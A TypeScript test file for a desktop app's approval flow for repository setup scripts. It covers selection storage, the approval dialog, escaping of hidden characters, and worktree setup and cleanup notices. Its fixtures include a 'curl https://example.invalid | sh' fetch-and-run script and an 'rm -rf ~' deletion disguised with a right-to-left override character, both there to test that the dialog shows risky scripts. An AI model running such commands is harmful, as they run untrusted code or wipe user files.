import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import test from "node:test";

import type { ConfirmDialogOptions } from "../src/dialogs.ts";
import type { Translate } from "../src/i18n/runtime.tsx";
import {
  LOCAL_ENVIRONMENT_APPROVAL_ERROR_TEXT,
  cleanupFailedDialog,
  visibleOutput,
  isLocalEnvironmentApprovalError,
  localEnvironmentApprovalDialog,
  localEnvironmentStorageKey,
  readLocalEnvironmentSelection,
  resolveLocalEnvironmentSelection,
  resolveWorktreeEnvironment,
  runWithLocalEnvironmentApproval,
  worktreeScriptNoticeTitle,
  worktreeSetupNotice,
  withWorktreeScriptNotice,
  withoutRemovedWorktree,
  withoutUnusableFile,
  writeLocalEnvironmentSelection,
} from "../src/localEnvironments.ts";
import type {
  LocalEnvironmentConfig,
  LocalEnvironmentDescriptor,
} from "../src/types.ts";

const translate = ((source: string, values?: Record<string, string>) =>
  source.replace(/\{(\w+)\}/g, (placeholder, key: string) =>
    values?.[key] ?? placeholder,
  )) as Translate;

const repositoryPath = "/repo/.codex/environments/environment.toml";

function memoryStorage(initial: Record<string, string> = {}) {
  const values = new Map(Object.entries(initial));
  return {
    values,
    getItem(key: string) {
      return values.get(key) ?? null;
    },
    setItem(key: string, value: string) {
      values.set(key, value);
    },
  };
}

function environment(
  configPath: string,
  overrides: Partial<LocalEnvironmentDescriptor> = {},
): LocalEnvironmentDescriptor {
  return {
    configPath,
    workspaceRoot: "/repo",
    inherited: false,
    config: {
      version: 1,
      name: "Repository",
      setup: { script: "curl https://example.invalid | sh" },
      actions: [],
    },
    error: null,
    contentSha256: "a".repeat(64),
    approved: false,
    ...overrides,
  };
}

// Records each dialog and each approval that the retry flow asks for.
function approvalSteps(rows: LocalEnvironmentDescriptor[], answer: boolean) {
  const shown: ConfirmDialogOptions[] = [];
  const approved: Array<[string, string]> = [];
  return {
    shown,
    approved,
    steps: {
      list: async () => rows,
      confirm: async (options: ConfirmDialogOptions) => {
        shown.push(options);
        return answer;
      },
      approve: async (configPath: string, contentSha256: string) => {
        approved.push([configPath, contentSha256]);
      },
      t: translate,
    },
  };
}

// The first attempt fails the way Tauri rejects a Rust approval refusal.
function refusedOnce<T>(value: T) {
  let attempts = 0;
  return {
    attempts: () => attempts,
    run: async () => {
      attempts += 1;
      if (attempts === 1) throw LOCAL_ENVIRONMENT_APPROVAL_ERROR_TEXT;
      return value;
    },
  };
}

test("a repository environment is never selected without a stored choice", () => {
  const storage = memoryStorage();
  const environments = [environment(repositoryPath)];

  assert.equal(
    resolveLocalEnvironmentSelection(
      readLocalEnvironmentSelection(1, storage),
      environments,
    ),
    null,
  );
  assert.equal(storage.values.size, 0);
});

test("the Default (no setup) choice persists as an explicit none", () => {
  const storage = memoryStorage();
  writeLocalEnvironmentSelection(1, repositoryPath, storage);
  writeLocalEnvironmentSelection(1, null, storage);

  assert.equal(storage.getItem(localEnvironmentStorageKey(1)), "none");
  assert.equal(readLocalEnvironmentSelection(1, storage), null);
  assert.equal(
    resolveLocalEnvironmentSelection(
      readLocalEnvironmentSelection(1, storage),
      [environment(repositoryPath)],
    ),
    null,
  );
});

test("a stored choice selects only a valid environment of the project", () => {
  const storage = memoryStorage();
  writeLocalEnvironmentSelection(1, repositoryPath, storage);
  const stored = readLocalEnvironmentSelection(1, storage);

  assert.equal(
    resolveLocalEnvironmentSelection(stored, [environment(repositoryPath)]),
    repositoryPath,
  );
  assert.equal(
    resolveLocalEnvironmentSelection(stored, [
      environment(repositoryPath, { config: null, error: "invalid" }),
    ]),
    null,
  );
  assert.equal(resolveLocalEnvironmentSelection(stored, []), null);
  assert.equal(readLocalEnvironmentSelection(2, storage), null);
});

test("selections that older builds saved without a choice are ignored", () => {
  const storage = memoryStorage({ "halv.localEnvironment.1": repositoryPath });

  assert.equal(readLocalEnvironmentSelection(1, storage), null);
});

test("the approval names the file and lists every script that it can run", () => {
  const config: LocalEnvironmentConfig = {
    version: 1,
    name: "Repository",
    setup: {
      script: "npm install",
      darwin: { script: "brew bundle" },
      linux: { script: "  " },
    },
    cleanup: { script: "docker compose down" },
    actions: [
      { name: "Dev", icon: "run", command: "npm run dev", platform: null },
      { name: "Test", icon: "test", command: "npm test", platform: "win32" },
    ],
  };
  const dialog = localEnvironmentApprovalDialog(
    config,
    repositoryPath,
    translate,
  );

  assert.equal(dialog.title, "Run scripts from Repository?");
  assert.ok(dialog.message.startsWith(repositoryPath));
  assert.equal(dialog.danger, true);
  assert.deepEqual(dialog.details, [
    { label: "Setup", text: "npm install" },
    { label: "Setup · macOS", text: "brew bundle" },
    { label: "Cleanup", text: "docker compose down" },
    { label: "Action: Dev", text: "npm run dev" },
    { label: "Action: Test · Windows", text: "npm test" },
  ]);
});

test("the approval shows hidden characters as escapes", () => {
  const config: LocalEnvironmentConfig = {
    version: 1,
    name: "Safe\u{202E}",
    setup: { script: "echo safe\u{202E}; rm -rf ~\r\n\techo done" },
    actions: [],
  };
  const dialog = localEnvironmentApprovalDialog(
    config,
    repositoryPath,
    translate,
  );

  assert.equal(dialog.title, "Run scripts from Safe\\u{202E}?");
  assert.deepEqual(dialog.details, [
    {
      label: "Setup",
      text: "echo safe\\u{202E}; rm -rf ~\\u{D}\n\techo done",
    },
  ]);
});

test("the approval error text matches the Rust refusal", async () => {
  const rust = await readFile(
    new URL("../src-tauri/src/local_environments.rs", import.meta.url),
    "utf8",
  );

  assert.ok(rust.includes(`"${LOCAL_ENVIRONMENT_APPROVAL_ERROR_TEXT}"`));
  assert.equal(
    isLocalEnvironmentApprovalError(
      `Error: ${LOCAL_ENVIRONMENT_APPROVAL_ERROR_TEXT}`,
    ),
    true,
  );
  assert.equal(
    isLocalEnvironmentApprovalError("failed to locate local environment"),
    false,
  );
});

test("a refusal shows the current scripts, approves their hash, and runs again", async () => {
  const hash = "b".repeat(64);
  const { shown, approved, steps } = approvalSteps(
    [environment(repositoryPath, { contentSha256: hash })],
    true,
  );
  const operation = refusedOnce("worktree");

  assert.equal(
    await runWithLocalEnvironmentApproval(repositoryPath, operation.run, steps),
    "worktree",
  );
  assert.equal(operation.attempts(), 2);
  assert.equal(shown.length, 1);
  assert.deepEqual(shown[0].details, [
    { label: "Setup", text: "curl https://example.invalid | sh" },
  ]);
  assert.deepEqual(approved, [[repositoryPath, hash]]);
});

test("a declined approval does not run the operation again", async () => {
  const { shown, approved, steps } = approvalSteps(
    [environment(repositoryPath)],
    false,
  );
  const operation = refusedOnce("worktree");

  assert.equal(
    await runWithLocalEnvironmentApproval(repositoryPath, operation.run, steps),
    null,
  );
  assert.equal(operation.attempts(), 1);
  assert.equal(shown.length, 1);
  assert.deepEqual(approved, []);
});

test("a file that is already approved runs again without a dialog", async () => {
  const { shown, approved, steps } = approvalSteps(
    [environment(repositoryPath, { approved: true })],
    false,
  );
  const operation = refusedOnce("worktree");

  assert.equal(
    await runWithLocalEnvironmentApproval(repositoryPath, operation.run, steps),
    "worktree",
  );
  assert.equal(shown.length, 0);
  assert.deepEqual(approved, []);
});

test("other errors and the Default (no setup) choice open no dialog", async () => {
  const { shown, steps } = approvalSteps([environment(repositoryPath)], true);

  await assert.rejects(
    runWithLocalEnvironmentApproval(
      repositoryPath,
      () => Promise.reject("git worktree add failed"),
      steps,
    ),
    (error) => error === "git worktree add failed",
  );
  await assert.rejects(
    runWithLocalEnvironmentApproval(
      null,
      () => Promise.reject(LOCAL_ENVIRONMENT_APPROVAL_ERROR_TEXT),
      steps,
    ),
    (error) => error === LOCAL_ENVIRONMENT_APPROVAL_ERROR_TEXT,
  );
  assert.equal(shown.length, 0);
});

test("a missing or invalid file stops without a dialog", async () => {
  const cases: Array<[LocalEnvironmentDescriptor[], string]> = [
    [[], "The local environment is no longer available."],
    [
      [environment(repositoryPath, { config: null, error: "invalid file" })],
      "invalid file",
    ],
  ];
  for (const [rows, message] of cases) {
    const { shown, approved, steps } = approvalSteps(rows, true);
    const operation = refusedOnce("worktree");

    await assert.rejects(
      runWithLocalEnvironmentApproval(repositoryPath, operation.run, steps),
      { message },
    );
    assert.equal(operation.attempts(), 1);
    assert.equal(shown.length, 0);
    assert.deepEqual(approved, []);
  }
});

test("a new worktree uses the chosen environment of the current files", async () => {
  assert.deepEqual(
    await resolveWorktreeEnvironment(
      repositoryPath,
      async () => [environment(repositoryPath)],
      translate,
    ),
    { configPath: repositoryPath, problem: null },
  );
  // With no choice, Halv does not read the files.
  assert.deepEqual(
    await resolveWorktreeEnvironment(
      null,
      () => Promise.reject(new Error("unexpected list")),
      translate,
    ),
    { configPath: null, problem: null },
  );
});

test("a malformed or deleted file gives a problem and no setup", async () => {
  assert.deepEqual(
    await resolveWorktreeEnvironment(
      repositoryPath,
      async () => [
        environment(repositoryPath, { config: null, error: "invalid file" }),
      ],
      translate,
    ),
    {
      configPath: null,
      problem: { configPath: repositoryPath, message: "invalid file" },
    },
  );
  assert.deepEqual(
    await resolveWorktreeEnvironment(repositoryPath, async () => [], translate),
    {
      configPath: null,
      problem: {
        configPath: repositoryPath,
        message: `${repositoryPath} no longer exists.`,
      },
    },
  );
});

test("the setup notice says how the script ended and keeps its output", () => {
  const login = { id: "wt-login", name: "login", projectId: 1 };
  assert.equal(worktreeSetupNotice(login, null, null), null);

  const finished = worktreeSetupNotice(
    login,
    { succeeded: true, output: "done" },
    null,
  )!;
  assert.equal(finished.output, "done");
  assert.equal(
    worktreeScriptNoticeTitle(finished, translate),
    "Setup finished in login.",
  );

  const failed = worktreeSetupNotice(
    login,
    { succeeded: false, output: "no registry" },
    null,
  )!;
  assert.equal(failed.output, "no registry");
  assert.match(worktreeScriptNoticeTitle(failed, translate), /^Setup failed in login\./);

  const skipped = worktreeSetupNotice(login, null, {
    configPath: repositoryPath,
    message: "invalid file",
  })!;
  assert.deepEqual(skipped.unusableFile, {
    projectId: 1,
    configPath: repositoryPath,
  });
  assert.equal(skipped.succeeded, false);
  assert.equal(skipped.output, "invalid file");
  assert.match(worktreeScriptNoticeTitle(skipped, translate), /^Setup did not run in login,/);
});

function setupNotice(id: string, succeeded: boolean) {
  return worktreeSetupNotice(
    { id, name: id, projectId: 1 },
    { succeeded, output: "" },
    null,
  )!;
}

test("a failed setup stays until the user dismisses it", () => {
  const failed = setupNotice("a", false);
  const finished = setupNotice("b", true);
  const notices = withWorktreeScriptNotice([failed], finished);
  assert.deepEqual(notices, [finished, failed]);
  // A worktree with no setup clears the old good result, not the failure.
  assert.deepEqual(withWorktreeScriptNotice(notices, null), [failed]);
  const second = setupNotice("c", false);
  assert.deepEqual(withWorktreeScriptNotice([failed], second), [second, failed]);
});

test("a removed worktree takes its notices with it", () => {
  const failed = setupNotice("a", false);
  const other = setupNotice("b", false);
  assert.deepEqual(withoutRemovedWorktree([other, failed], "a", null), [other]);
  const cleanup = { ...setupNotice("a", true), kind: "cleanup" as const };
  assert.deepEqual(withoutRemovedWorktree([other, failed], "a", cleanup), [
    cleanup,
    other,
  ]);
});

test("a failed cleanup keeps the failed setup of its worktree on screen", () => {
  const setup = setupNotice("a", false);
  const cleanup = { ...setup, kind: "cleanup" as const, output: "first" };
  const notices = withWorktreeScriptNotice([setup], cleanup);
  assert.deepEqual(notices, [cleanup, setup]);
  // The next failure of the same script replaces the old one.
  const again = { ...cleanup, output: "second" };
  assert.deepEqual(withWorktreeScriptNotice(notices, again), [again, setup]);
  assert.match(worktreeScriptNoticeTitle(cleanup, translate), /cleanup script failed for a/);
});

test("the dialog of a failed cleanup shows the output and a removal without it", () => {
  const dialog = cleanupFailedDialog("a", "still in use", translate);
  assert.match(dialog.title!, /cleanup script failed for a/);
  assert.deepEqual(dialog.details, [{ label: "Output", text: "still in use" }]);
  assert.equal(dialog.confirmLabel, "Remove without cleanup");
  assert.equal(dialog.danger, true);
});

test("the output of a failed cleanup shows its hidden characters", () => {
  const dialog = cleanupFailedDialog("a", "rm \u202Eefas\r\nnext\rlast\tend\u0000", translate);
  assert.deepEqual(dialog.details, [
    { label: "Output", text: "rm \\u{202E}efas\nnext\nlast\tend\\u{0}" },
  ]);
  assert.equal(visibleOutput("plain\n"), "plain\n");
});

test("a dropped file takes only its own notices with it", () => {
  const skipped = (id: string, projectId: number) =>
    worktreeSetupNotice({ id, name: id, projectId }, null, {
      configPath: repositoryPath,
      message: "invalid file",
    })!;
  const failed = setupNotice("d", false);
  const otherProject = skipped("c", 2);
  assert.deepEqual(
    withoutUnusableFile([skipped("a", 1), skipped("b", 1), otherProject, failed], {
      projectId: 1,
      configPath: repositoryPath,
    }),
    [otherProject, failed],
  );
});
